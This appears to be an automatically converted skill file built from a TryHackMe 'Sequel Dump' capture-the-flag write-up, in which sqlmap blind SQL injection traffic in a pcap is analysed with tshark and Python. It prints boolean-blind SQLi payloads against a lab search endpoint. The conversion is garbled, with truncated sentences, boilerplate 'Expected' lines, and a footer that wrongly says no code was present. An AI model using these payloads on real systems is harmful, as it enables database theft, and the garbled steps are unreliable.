---
id: challenge-tryhackme-sequel-dump-hackfinity-battle-1b08c3
name: TryHackMe Sequel Dump Hackfinity Battle
description: > Source: https://medium.com/@jalilayed/tryhackme-sequel-dump-hackfinity-battle-69013baa97a4 [Hackfinity Battle](https://medium-com.translate.goog/tag/hackfinity-battle?source=post_page---header_tags--69013baa97a4------------------------------------------&_x_tr_sl=auto&_x_tr_tl=en&_x_tr_hl=en) [Tryhack](https://medium-com.translate.goog/tag/tryhack?source=post_page---header_tags--69013baa97a4------------------------------------------&_x_tr_sl=auto&_x_tr_tl=en&_x_tr_hl=en) [Ctf](https://medium-com.translate.goog/tag/ctf?source=post_page---header_tags--69013baa97a4-------------------------------
category: web
triggers: [tryhackme sequel dump hackfinity battle, web, tryhackme, sequel, dump, hackfinity, battle]
tools: [curl]
artifacts: [.pcapng, .csv]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: url-writeups4-2026-12-03-08a1c7bf541b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# TryHackMe Sequel Dump Hackfinity Battle

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `url-writeups4-2026-12-03-08a1c7bf541b.json` (`TECH-6128202DAD4A1CE8`)
**Source validation:** `imported`

## When to use

- TryHackMe Sequel Dump Hackfinity Battle
- web

## Steps

### 1. Enumeration Phase

Press enter or click to view image in full size html Frame 23252: 449 bytes on wire (3592 bits), 449 bytes captured (3592 bits) on interface eth0, id 0 Ethernet II, Src: VMware_76:32:b1 (00:0c:29:76:32:b1), Dst: VMware_e8:af:99 (00:50:56:e8:af:99) Internet Protocol Version 4, Src: 172.16.175.128, Dst: 10.10.195.62 Transmission Control Protocol, Src Port: 43124, Dst Port: 80, Seq: 1, Ack: 1, Len: 395 Hypertext Transfer Protocol GET /search_app/search.php?query=1%20AND%20ORD%28MID%28%28SELECT%20IFNULL%28CAST%28%60description%60%20AS%20NCHAR%29%2C0x20%29%20FROM%20profile_db.%60profiles%60%20ORDER%20BY%20id%20LIMIT%202%2C1%29%2C83%2C1%29%29%3E100 HTTP/1.1\r\n Request Method: GET Request URI: /se

**Expected:** Section objective confirmed.

### 2. Manually Extracting the data

We can manually extract the data by following same login `sqlmap` is using, here an example, below are the queries `sqlmap` using the get the last character, position 41 in `description` field. "50964","156","/search_app/search.php?query=1 AND ORD(MID((SELECT IFNULL(CAST(`description` AS NCHAR),0x20) FROM profile_db.`profiles` ORDER BY id LIMIT 6,1),41,1))>64" "50990","156","/search_app/search.php?query=1 AND ORD(MID((SELECT IFNULL(CAST(`description` AS NCHAR),0x20) FROM profile_db.`profiles` ORDER BY id LIMIT 6,1),41,1))>96" "51022","156","/search_app/search.php?query=1 AND ORD(MID((SELECT IFNULL(CAST(`description` AS NCHAR),0x20) FROM profile_db.`profiles` ORDER BY id LIMIT 6,1),41,1))>112

**Expected:** Section objective confirmed.

### 3. Automatic Getting the Flag Using Python Script

We can use `python` script to read the extracted queries from `Wireshark`, we can use `Tshark` for this, one command we can use is: tshark -r challenge.pcapng -Y "http.request.uri contains "ORD%28MID%28%28SELECT%20IFNULL%28CAST%28%60description%60%20AS%20NCHAR%29%2C0x20%29%20FROM%20profile_db.%60profiles%60%20ORDER%20BY%20id%20LIMIT" and http.request.uri contains "description" and http.response.code == 200 " -T fields -e frame.number -e http.content_length -e http.request.uri -E separator=, -E quote=d | python3 -c 'import sys, urllib.parse; [print(urllib.parse.unquote(line), end="") for line in sys.stdin]' > 1.csv We can then run python script to read all the queries targeting description da

**Expected:** Section objective confirmed.

### 4. Want the Full Walk through?

[**_YouTube video walk through here_**](https://translate.google.com/website?sl=auto&tl=en&hl=en&u=https://youtu.be/Wjz8igduiDw) [https://youtu.be/Wjz8igduiDw](https://translate.google.com/website?sl=auto&tl=en&hl=en&u=https://youtu.be/Wjz8igduiDw) Press enter or click to view image in full size

**Expected:** Section objective confirmed.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
